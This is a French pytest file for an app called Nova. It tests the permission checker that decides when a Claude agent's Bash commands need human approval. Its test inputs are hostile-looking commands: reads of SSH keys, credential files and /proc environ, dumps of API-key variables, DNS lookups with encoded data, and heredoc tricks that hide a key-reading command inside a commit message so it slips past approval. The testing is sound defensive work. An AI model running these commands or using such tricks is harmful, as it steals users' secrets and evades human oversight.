"""Relecture n°3, lot sécurité : le Bash de Claude est lu de façon sûre par défaut. En Auto, une commande ne passe
sans validation que si Nova la comprend entièrement (mots littéraux, pas de cd, pas de variable posée devant,
redirections vers /dev/null seulement, chaque chemin vérifié). Ce que Nova ne peut pas vérifier ($HOME, `…`, « \\ »,
cd sans cible connue) n'est jamais couvert par « Toujours ». Réseau et variables d'environnement validés aussi pour
run_shell."""

import asyncio
import os
from pathlib import Path
from types import SimpleNamespace

import pytest

from backend import oskit
from backend.agent import Agent, _bash_doubt, _bash_parse, _secret_cd, _secret_word_in
from mcp_servers.macos_tools import classify_shell

HOME = Path.home()
YES = SimpleNamespace(approved=True, always_session=True)


@pytest.fixture
def macos(monkeypatch):
    monkeypatch.setattr(oskit, "OS", "macos")
    monkeypatch.setattr(oskit, "IS_MAC", True)
    monkeypatch.setattr(oskit, "IS_LINUX", False)
    monkeypatch.setattr(oskit, "IS_WIN", False)
    monkeypatch.setattr(oskit, "shell_sandbox", lambda: ("sandbox-exec", ""))


@pytest.fixture
def projet(tmp_path):
    (tmp_path / "src").mkdir()
    (tmp_path / "src" / "main.py").write_text("def main():\n    pass  # TODO\n", encoding="utf-8")
    return tmp_path


def _decider(mode: str = "auto", cwd: Path | str | None = None, answer=None):
    asked: list[tuple[str, str]] = []
    answer = answer or SimpleNamespace(approved=False)

    async def ask(name, args, reason, risk="", conversation_id=None, **_k):
        asked.append((reason, risk))
        return answer

    fake = SimpleNamespace(permission_mode=mode, confirm_critical_external=True, broker=SimpleNamespace(ask=ask),
                           _session_allowed={})

    def decide(tool, args, conversation_id="c"):
        allow, _ = asyncio.run(Agent.decide_external(fake, tool, args, conversation_id=conversation_id,
                                                     cwd=str(cwd) if cwd is not None else None))
        return allow, bool(asked and asked.pop())

    decide.asked = asked
    return decide


def _toujours(cwd):
    """Décideur en Auto où « Toujours » a déjà été donné pour Claude·Bash dans la conversation."""
    decide = _decider(cwd=cwd, answer=YES)
    assert decide("Bash", {"command": "npm install"}) == (True, True)
    assert decide("Bash", {"command": "npm install"}) == (True, False)
    return decide


# ---------------------------------------------------------------- 1. « 2>/dev/null » n'est pas un dossier
@pytest.mark.parametrize("cmd", ["rg -uu 'PRIVATE KEY' 2>/dev/null", "grep -r 'PRIVATE KEY' 2>/dev/null",
                                 "rg -uu 'PRIVATE KEY' 2>&1", "grep -rI oauth_token 2>/dev/null | head",
                                 "2>/dev/null grep -r KEY", "rg KEY 2> /dev/null", "grep -r KEY >/dev/null 2>&1",
                                 "rg -uu 'PRIVATE KEY' &>/dev/null"])
def test_redirection_apres_une_recherche_depuis_le_dossier_personnel(macos, cmd):
    assert _secret_word_in(cmd, HOME) is not None
    assert _toujours(HOME)("Bash", {"command": cmd}) == (True, True)


@pytest.mark.parametrize("cmd", ["grep -r 'PRIVATE KEY' 2>/dev/null ~", "rg -uu KEY 2>/dev/null /",
                                 "grep -r KEY 2>&1 ~/.ssh", "rg KEY 2>/dev/null ~ | head"])
def test_redirection_avant_le_dossier_depuis_un_projet(macos, projet, cmd):
    assert _secret_word_in(cmd, projet) is not None
    assert _toujours(projet)("Bash", {"command": cmd}) == (True, True)


@pytest.mark.parametrize("cmd", ["grep -r '|' ~", "grep -r ';' ~", "rg '&&' /", "grep -r '>' ~"])
def test_operateur_entre_guillemets_n_est_pas_un_operateur(macos, projet, cmd):
    assert _secret_word_in(cmd, projet) is not None


# ---------------------------------------------------------------- 2, 4, 7. variables ($PWD, $HOME, autres)
@pytest.mark.parametrize("cmd", ["cat $PWD/.config/gh/hosts.yml", "cat ${PWD}/.ssh/config", "grep -r PRIVATE $PWD",
                                 "rg -uu token $PWD/.config", 'cat "$PWD/.ssh/config"'])
def test_pwd_est_le_dossier_de_claude(macos, cmd):
    assert _secret_word_in(cmd, HOME) is not None
    assert _toujours(HOME)("Bash", {"command": cmd}) == (True, True)


@pytest.mark.parametrize("cmd", ["cat $OLDPWD/.ssh/config", "X=~; cat $X/.ssh/config",
                                 "cat $XDG_CONFIG_HOME/gh/hosts.yml", "echo $GEMINI_API_KEY",
                                 'echo "${ANTHROPIC_API_KEY}"', "printf %s $ANTHROPIC_API_KEY",
                                 "cat `echo ~/.ssh/config`", "cat $(echo ~/.ssh)/config", "ls $HOME",
                                 "cat ${HOME}/notes.txt",
                                 "cat <<EOF\n$HOME\nEOF", "cat $'\\x7e/.ssh/config'"])
def test_toute_expansion_est_validee_meme_apres_toujours(macos, projet, cmd):
    decide = _toujours(projet)
    assert decide("Bash", {"command": cmd}) == (True, True)
    assert decide("Bash", {"command": cmd}) == (True, True)


@pytest.mark.parametrize("cmd", ["cat $HOME/.config/gh/hosts.yml", "cat ${HOME}/.aws/config",
                                 "grep -r 'PRIVATE KEY' $HOME", "cat $HOME/.ssh/config", "tar cz $HOME/.ssh",
                                 "rg token ${HOME}/.config/gh"])
def test_home_de_git_bash_sous_windows(macos, monkeypatch, projet, cmd):
    monkeypatch.setattr(oskit, "IS_WIN", True)
    monkeypatch.delenv("HOME", raising=False)
    assert _secret_word_in(cmd, projet) is not None
    decide = _toujours(projet)
    assert decide("Bash", {"command": cmd}) == (True, True)
    monkeypatch.setattr(oskit, "IS_WIN", False)
    assert _secret_word_in(cmd, projet) is not None


def test_home_sans_secret_reste_hors_des_secrets(macos, projet):
    assert _secret_word_in("cat $HOME/notes.txt", projet) is None
    assert _secret_word_in("cat $HOMEX/.ssh/config", projet) is None   # autre variable : validée par _bash_doubt
    assert _bash_doubt("cat $HOMEX/.ssh/config", projet) is not None


# ---------------------------------------------------------------- 3. cd en deux temps, nom nu
@pytest.mark.parametrize("cmd", ["cd ~/.config && cd gh && cat hosts.yml",
                                 "cd ~/Library && cd Keychains && cat login.keychain-db",
                                 "cd ~/.config && pushd gh && cat hosts.yml", "cd ~/.config; cd gh; cat hosts.yml",
                                 "cd .config && cd gh && cat hosts.yml", "cd ~/.aws && cat config",
                                 "cd ~/.config/gh && cat hosts.yml"])
def test_cd_en_deux_temps(macos, cmd):
    assert _secret_word_in(cmd, HOME) is not None
    assert _toujours(HOME)("Bash", {"command": cmd}) == (True, True)


# ---------------------------------------------------------------- 5. cd d'une commande précédente
def test_le_bash_de_claude_repart_de_son_dossier():
    from mcp_servers import claude_delegate

    source = Path(claude_delegate.__file__).read_text(encoding="utf-8")
    assert 'env["CLAUDE_BASH_MAINTAIN_PROJECT_WORKING_DIR"] = "1"' in source


@pytest.mark.parametrize("cmd", ["cd ~/.config", "cd ~/Library", "cd ~/.aws", "pushd ~/.config/gh", "cd .config",
                                 "cd Library", "cd /", "cd ~/.config >/dev/null"])
def test_cd_vers_un_dossier_de_secrets_jamais_couvert_par_toujours(macos, cmd):
    assert _secret_cd(cmd, HOME) is not None
    decide = _toujours(HOME)
    assert decide("Bash", {"command": cmd}) == (True, True)
    assert decide("Bash", {"command": cmd}) == (True, True)


def test_cd_dans_le_projet_reste_couvert_par_toujours(macos, projet):
    decide = _decider(cwd=projet, answer=YES)
    assert decide("Bash", {"command": "cd src && npm test"}) == (True, True)
    assert decide("Bash", {"command": "cd src && npm test"}) == (True, False)
    assert decide("Bash", {"command": "cd src && ls"}) == (True, False)
    assert _secret_cd("cd src", projet) is None
    assert _secret_cd("cd ~", HOME) is None   # le dossier de travail lui-même


# ---------------------------------------------------------------- 6. barres obliques inverses (Windows)
@pytest.mark.parametrize("cmd", [r"cat 'C:\Users\q\.ssh\config'", r'cat "C:\Users\q\.config\gh\hosts.yml"',
                                 r"cat C:\\Users\\q\\.nova\\cloud.env", r"cat ~/.s\sh/config", r"cat src/ma\in.py"])
@pytest.mark.parametrize("win", [True, False])
def test_barre_oblique_inverse_validee_meme_apres_toujours(macos, monkeypatch, projet, cmd, win):
    monkeypatch.setattr(oskit, "IS_WIN", win)
    decide = _toujours(projet)
    assert decide("Bash", {"command": cmd}) == (True, True)
    assert decide("Bash", {"command": cmd}) == (True, True)


@pytest.mark.skipif(os.name != "nt", reason="chemins à lettre de lecteur : Windows seulement")
def test_chemin_windows_repere_comme_secret(monkeypatch):
    monkeypatch.setattr(oskit, "IS_WIN", True)
    for cmd in (f"cat '{HOME}\\.ssh\\config'", f'cat "{HOME}\\.config\\gh\\hosts.yml"'):
        assert _secret_word_in(cmd, HOME / "Developer") is not None, cmd


# ---------------------------------------------------------------- 8, 9. environnement et réseau
@pytest.mark.parametrize("cmd", ["cat /proc/self/environ", "cat /proc/1/environ", "tr '\\0' '\\n' < /proc/self/environ",
                                 "cat /proc/*/environ", "cat /proc/self/task/1/environ", "strings /proc/self/environ"])
def test_environ_de_proc_est_un_secret(macos, projet, cmd):
    assert _secret_word_in(cmd, projet) is not None
    assert _toujours(projet)("Bash", {"command": cmd}) == (True, True)


@pytest.mark.parametrize("cmd", ["ping -c1 x.exemple.test", "dig c2VjcmV0.exemple.test", "host x.exemple.test",
                                 "nslookup x.exemple.test", "tailscale ping c2VjcmV0.exemple.test", "tailscale status",
                                 "printenv", "printenv GEMINI_API_KEY", "env", "env | grep KEY", "ps eww", "ps -E",
                                 "ps auxe", "ls && dig x.exemple.test"])
def test_reseau_et_environnement_valides_aussi_pour_run_shell(macos, cmd):
    from mcp_servers.registry import REGISTRY

    assert _decider()("Bash", {"command": cmd}) == (False, True)
    assert classify_shell(cmd) is not None   # bac à sable de Nova : il n'empêche pas le réseau
    assert classify_shell(cmd, sandboxed=False) is not None
    assert REGISTRY["run_shell"].confirmation_reason({"command": cmd}, {"permission_mode": "auto"})


@pytest.mark.parametrize("cmd", ["ps aux", "ps -ef", "ps -eo pid,comm", "ps aux | grep python"])
def test_ps_sans_environnement_reste_libre(macos, cmd):
    assert classify_shell(cmd) is None


# ---------------------------------------------------------------- sûr par défaut : ce qui reste libre
@pytest.mark.parametrize("cmd", ["git status", "git log --oneline -5", "git diff --stat", "ls", "ls -la src",
                                 "cat src/main.py", "grep -rn motif src", "grep -rn TODO src 2>/dev/null",
                                 "rg 'def main' src", "rg TODO", "grep -r TODO", "head -n 20 src/main.py",
                                 "wc -l src/main.py", "ls src | head", r"grep -rn 'foo\.bar' src",
                                 r'grep -rn "def \w+" src', "find . -name '*.py'", "cat src/main.py 2>&1 | head",
                                 "git status && git diff", "ls -la ~", "du -sh src", "cat backend/{agent,config}.py",
                                 "grep -rn cd src", "echo bonjour", "git log --grep=fix -- src/main.py",
                                 "ls src >/dev/null 2>&1", "cd src && ls", "pushd src", "cd src; grep -n TODO main.py",
                                 "sleep 2; git status"])
def test_lectures_ordinaires_libres_dans_un_projet(macos, projet, cmd):
    assert _bash_doubt(cmd, projet) is None, cmd
    assert _secret_word_in(cmd, projet) is None, cmd
    assert _decider(cwd=projet)("Bash", {"command": cmd}) == (True, False), cmd


# Comprises, mais validées en Auto : « Toujours » peut les couvrir.
@pytest.mark.parametrize("cmd", ["LC_ALL=C sort src/main.py", "cat src/main.py > out.txt",
                                 "cat < src/main.py", "cat <<'EOF'\ntexte\nEOF", "cat <<< texte",
                                 "cat src/main.py >> journal.txt"])
def test_comprises_mais_validees(macos, projet, cmd):
    doubt = _bash_doubt(cmd, projet)
    assert doubt is not None and doubt[1], cmd
    assert _decider(cwd=projet)("Bash", {"command": cmd}) == (False, True)
    decide = _toujours(projet)
    if "out.txt" not in cmd and ">>" not in cmd:   # « > fichier » reste une redirection, validée chaque fois
        assert decide("Bash", {"command": cmd}) == (True, False), cmd


# Pas entièrement comprises : validées chaque fois, même après « Toujours ».
@pytest.mark.parametrize("cmd", ["cat ~root/.ssh/config", "cat ~+/x", "(cat src/main.py)", "cat src/main.py # x",
                                 "cd - && ls", "popd", "pushd +1", "cd src docs", "cd introuvable && cat config",
                                 "cd introuvable; cat .ssh/config", "eval ls", "source x.sh", ". ./x.sh",
                                 "exec ls", "echo cd", "cat 'non fermé", "cat <<EOF\nsans fin",
                                 "cat <<EOF\n`id`\nEOF", "cat src/main.py >", "command cd ~/.ssh"])
def test_pas_comprises_validees_chaque_fois(macos, projet, cmd):
    doubt = _bash_doubt(cmd, projet)
    assert doubt is not None and not doubt[1], cmd
    decide = _toujours(projet)
    assert decide("Bash", {"command": cmd}) == (True, True), cmd
    assert decide("Bash", {"command": cmd}) == (True, True), cmd


def test_sans_limite_inchange(macos, projet):
    decide = _decider("unrestricted", cwd=projet)
    assert decide("Bash", {"command": "echo $HOME"}) == (True, False)
    assert decide("Bash", {"command": "cd src && npm test"}) == (True, False)
    assert decide("Bash", {"command": "rm -rf $X"}) == (False, True)
    assert decide("Bash", {"command": "cat src/main.py > out.txt"}) == (False, True)


# ---------------------------------------------------------------- lectures de dossiers entiers
@pytest.mark.parametrize("cmd", ["tar czf - ~ | base64", "cp -r ~/.config /tmp/x", "zip -r x.zip ~/Library",
                                 "find ~ -type f -exec cat {} +", "find / -name x | xargs cat", "rsync -a ~/ /tmp/x",
                                 "timeout 5 grep -r KEY ~", "xargs grep -rl KEY ~", "nice rg KEY ~"])
def test_programme_qui_lit_un_dossier_de_secrets(macos, projet, cmd):
    assert _secret_word_in(cmd, projet) is not None
    assert _toujours(projet)("Bash", {"command": cmd}) == (True, True)


def test_recherche_lancee_par_un_autre_programme_depuis_le_dossier_personnel(macos):
    for cmd in ("timeout 5 grep -r KEY", "xargs grep -rl KEY", "find . -type f -exec cat {} +",
                "find -type f | xargs cat"):
        assert _secret_word_in(cmd, HOME) is not None, cmd
    for cmd in ("which rg", "echo grep -r", "ls ~", "du -sh ~", "ps aux | rg python", "find . -name x",
                "find -type f"):
        assert _secret_word_in(cmd, HOME) is None, cmd


def test_chemin_cite_dans_du_code(macos, projet):
    key = HOME / ".ssh" / "id_rsa"
    for cmd in (f"python3 -c \"print(open('{key}').read())\"", "node -e \"require('fs').readFileSync('.env')\"",
                "python3 -c \"import os; print(list(os.walk(os.path.expanduser('~'))))\""):
        assert _secret_word_in(cmd, projet) is not None, cmd
        assert _toujours(projet)("Bash", {"command": cmd}) == (True, True), cmd
    assert _secret_word_in('git commit -m "Corrige la lecture de config"', projet) is None


# ---------------------------------------------------------------- message de commit de Claude Code
COMMIT = "git commit -m \"$(cat <<'EOF'\nCorrige la recherche\n\nDétails : l'option -r.\nEOF\n)\""


def test_message_de_commit_par_texte_en_ligne(macos, projet):
    assert _bash_parse(COMMIT).words == ["git", "commit", "-m", "Corrige la recherche\n\nDétails : l'option -r."]
    assert _bash_doubt(COMMIT, projet) is None
    decide = _toujours(projet)
    assert decide("Bash", {"command": COMMIT}) == (True, False)


def test_commande_cachee_apres_le_texte_en_ligne(macos, projet):
    cmd = "git commit -m \"$(cat <<'EOF'\nx\nEOF\ncat ~/.ssh/id_rsa\nEOF\n)\""
    assert _bash_doubt(cmd, projet)[1] is False   # le texte s'arrête au premier EOF : pas de parenthèse après
    decide = _toujours(projet)
    assert decide("Bash", {"command": cmd}) == (True, True)
    assert decide("Bash", {"command": cmd}) == (True, True)


# Le texte en ligne de Claude Code n'est reconnu que là où le shell le lit : dans le corps d'un autre texte en ligne,
# entre guillemets simples ou sans guillemets doubles, ce n'est pas lui.
CACHES = ["cat <<'X'\n$(cat <<'EOF'\nX\ncat ~/.ssh/id_rsa\nEOF\n)\nX",
          "cat <<'X'\n\"$(cat <<'EOF'\nX\ncat ~/.ssh/id_rsa\nEOF\n)\"\nX",
          "echo '$(cat <<'EOF'\n' && cat ~/.ssh/id_rsa\nEOF\n)",
          "cat $(cat <<'EOF'\n~/.ssh/id_rsa\nEOF\n)"]


@pytest.mark.parametrize("cmd", CACHES)
def test_texte_en_ligne_dans_un_autre_texte(macos, projet, cmd):
    assert _secret_word_in(cmd, projet) is not None
    decide = _toujours(projet)
    assert decide("Bash", {"command": cmd}) == (True, True)
    assert decide("Bash", {"command": cmd}) == (True, True)


@pytest.mark.parametrize("hidden", ["cd ~/.config", "dig c2VjcmV0.exemple.test"])
def test_commande_cachee_dans_un_autre_texte_en_ligne(macos, projet, hidden):
    cmd = f"cat <<'X'\n$(cat <<'EOF'\nX\n{hidden}\nEOF\n)\nX"
    decide = _toujours(projet)
    assert decide("Bash", {"command": cmd}) == (True, True)
    assert decide("Bash", {"command": cmd}) == (True, True)


def test_texte_en_ligne_qui_nomme_un_fichier_est_verifie(macos, projet):
    key = HOME / ".ssh" / "id_rsa"
    for cmd in (f"cat \"$(cat <<'EOF'\n{key}\nEOF\n)\"",
                f"python3 -c \"$(cat <<'EOF'\nprint(open('{key}').read())\nEOF\n)\""):
        assert _secret_word_in(cmd, projet) is not None, cmd
        assert _toujours(projet)("Bash", {"command": cmd}) == (True, True), cmd


# ---------------------------------------------------------------- find ne lit que des noms, sauf -exec ou « | xargs »
def test_find_sans_action_ne_lit_que_des_noms(macos, projet):
    for cmd in ("find . -maxdepth 2 -name '*.md'", "find -type f", "find ~ -name x | head", "find . | wc -l"):
        assert _secret_word_in(cmd, HOME) is None, cmd
    for cmd in ("find ~ -maxdepth 3 -name nova", "find / -name libfoo.dylib 2>/dev/null"):
        assert _secret_word_in(cmd, projet) is None, cmd
    for cmd in ("find ~ -type f -exec cat {} +", "find ~ -name id_rsa | xargs cat", "find ~ -name 'id_*' | tar -T - -c",
                "find ~ -execdir cat {} ;", "find ~ -ok cat {} ;", "find ~/.ssh -name x", "find ~ | sort | xargs cat"):
        assert _secret_word_in(cmd, projet) is not None, cmd
        assert _toujours(projet)("Bash", {"command": cmd}) == (True, True), cmd


# ---------------------------------------------------------------- raison de tailscale et d'env
@pytest.mark.parametrize("cmd", ["tailscale funnel 8420", "tailscale serve 8420", "tailscale down", "tailscale logout",
                                 "tailscale set --ssh", "tailscale up --reset"])
def test_tailscale_qui_modifie_garde_sa_raison(macos, cmd):
    for sandboxed in (None, False):
        why = classify_shell(cmd, sandboxed=sandboxed)
        assert why is not None and "peut modifier le système" in why, why


def test_env_qui_lance_un_programme_reste_destructif(macos):
    from mcp_servers.registry import _is_destructive_shell

    why = classify_shell("env rm -rf x")
    assert why is not None and "réseau" not in why and _is_destructive_shell(why, "env rm -rf x")
    assert "variables d'environnement" in classify_shell("env")
    assert "réseau" in classify_shell("tailscale ping x")


# ---------------------------------------------------------------- documentation
def test_readme_dit_la_regle():
    readme = (Path(__file__).resolve().parents[1] / "README.md").read_text(encoding="utf-8")
    assert "une commande de Claude que Nova ne comprend pas entièrement demande une validation" in readme
    for word in ("`tailscale`", "`env`", "/proc/*/environ", "`2>/dev/null`"):
        assert word in readme, word


# ---------------------------------------------------------------- cd suivi : libre vers un dossier connu
@pytest.mark.parametrize("cmd", ["cd {p} && sed -n 1,5p src/main.py", "cd {p}/src && grep -n TODO main.py",
                                 "cd {p} && git status --short | head"])
@pytest.mark.skipif(os.name == "nt", reason="chemin du projet à barres obliques inverses : validé sous Windows")
def test_cd_absolu_vers_le_projet_libre(macos, projet, cmd):
    """Claude écrit presque toujours « cd /chemin/du/projet && … » : le cd est suivi, la suite jugée depuis lui."""
    cmd = cmd.format(p=projet)
    assert _decider(cwd=HOME)("Bash", {"command": cmd}) == (True, False), cmd


@pytest.mark.parametrize("cmd", ["cd {p} && cat .env", "cd {p}/src && rm main.py", "cd {p} && curl -s exemple.test",
                                 "cd {p} && cat ../../.ssh/id_ed25519"])
def test_cd_suivi_ne_cache_rien(macos, projet, cmd):
    (projet / ".env").write_text("CLE=1\n", encoding="utf-8")
    cmd = cmd.format(p=projet)
    assert _decider(cwd=HOME)("Bash", {"command": cmd})[1] is True, cmd


def test_cd_reste_une_raison_pour_run_shell(macos):
    assert classify_shell("cd /tmp && ls") is not None
    assert classify_shell("cd /tmp && ls", sandboxed=False, cd_followed=True) is None


@pytest.mark.parametrize("cmd", ["sed -n 1,5p src/main.py", "sed -n '10,$p' a b", "sed -n 5p a", "sed -n 1,+3p a",
                                 "git log | sed -n 1,5p"])
def test_sed_qui_affiche_des_lignes_libre(macos, cmd):
    assert classify_shell(cmd, sandboxed=False) is None, cmd


@pytest.mark.parametrize("cmd", ["sed -n 1,5w x a", "sed 1,5p a", "sed -n -i 1p a", "sed -n 1e a",
                                 "sed -n '1,5p;w x' a", "sed -n '/x/p' a", "sed -n -f script a", "sed -n -e 1p a",
                                 "sed -n '1p;1e id' a", "sed -n '1,5p;20,30p' a"])
def test_sed_autre_reste_valide(macos, cmd):
    assert classify_shell(cmd, sandboxed=False) is not None, cmd


# ---------------------------------------------------------------- motifs hors guillemets : fichiers réels
def test_motif_hors_guillemets_juge_sur_les_fichiers_trouves(macos, projet):
    (projet / "config").mkdir()
    (projet / "config" / "app.yaml").write_text("a: 1\n", encoding="utf-8")
    assert _secret_word_in("ls config/*.yaml", projet) is None
    assert _secret_word_in("grep -rn cle --include=*.yaml src", projet) is None
    assert _decider(cwd=projet)("Bash", {"command": "cat config/*.yaml"}) == (True, False)
    (projet / "config" / "config.local.yaml").write_text("b: 2\n", encoding="utf-8")
    assert _secret_word_in("cat config/*.yaml", projet) == "config/*.yaml"
    assert _secret_word_in("cat */*.yaml", projet) == "*/*.yaml"


@pytest.mark.parametrize("cmd", ["cat '*.pem'", "cat ~/.ss*/id*", "cat .e*", "grep -rn x --include=.env src",
                                 "grep -rn x --include=*.pem ~"])
def test_motif_douteux_reste_un_secret(macos, projet, cmd):
    assert _secret_word_in(cmd, projet if "~" not in cmd else HOME) is not None, cmd


# ---------------------------------------------------------------- jq et sed : du texte, pas des chemins
@pytest.mark.parametrize("cmd", ["gh run list --json databaseId --jq '.[0].databaseId'", "sed 's/^.*Z //' a.log",
                                 "jq '.[] | .name' a.json", "jq -r '.items[] | \"\\(.id) \\(.name)\"' a.json",
                                 "gh api x -q '.a'", "gh pr view 3 --json state --jq=.state"])
def test_filtres_jq_et_substitutions_sed_ne_sont_pas_des_secrets(macos, projet, cmd):
    assert _secret_word_in(cmd, projet) is None, cmd
    doubt = _bash_doubt(cmd, projet)
    assert doubt is None or doubt[1], cmd   # « Toujours » peut les couvrir


@pytest.mark.parametrize("cmd", ["jq . ~/.ssh/config", "sed -n '1r ~/.ssh/id_rsa' f",
                                 "jq --rawfile k ~/.ssh/id_rsa -n '$k'", "jq -f ~/.ssh/id_rsa x.json",
                                 "jq -n 'include \"~/.ssh/x\"; 1'"])
def test_jq_et_sed_qui_lisent_un_secret(macos, cmd):
    assert _secret_word_in(cmd, HOME) is not None, cmd
